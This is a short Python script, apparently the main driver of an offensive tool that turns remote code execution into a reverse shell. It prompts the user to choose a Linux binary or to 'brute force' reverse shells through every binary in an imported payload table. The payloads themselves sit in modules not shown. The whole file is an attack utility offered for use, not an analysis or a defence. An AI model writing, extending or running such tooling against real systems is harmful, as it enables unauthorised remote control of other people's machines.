from utils.try_rev_shell import *
from constants.constants import *

binary_list = PAYLOADS['lin'].keys()
binary_list_str = "\n- ".join(binary_list)

def rce_to_revshell():
    print(LINE_SEPARATOR)
    print(f"INFO: This is a python script to speed up your way form RCE to Rev Shell")
    print(f"INFO: The script attempts to obtain a reverse shell using one or all of the following binaries:"
          f"\n{DASH_SEPARATOR}\n- {binary_list_str}\n{DASH_SEPARATOR}")

    use_single_binary = input("INFO: Would you like to use specific binary? (y/n): ").lower() != "n"

    if use_single_binary:
        while True:
            binary = input("INFO: Choose binary: ")

            if binary.strip().lower() not in binary_list:
                print("INFO: You didn't choose a valid binary. Try again.")
            else:
                iterate_techniques(binary)
                break
    else:
        print("INFO: Fasten your seat belts because we start some serious Rev Shell brute forcing...")
        iterate_binaries()
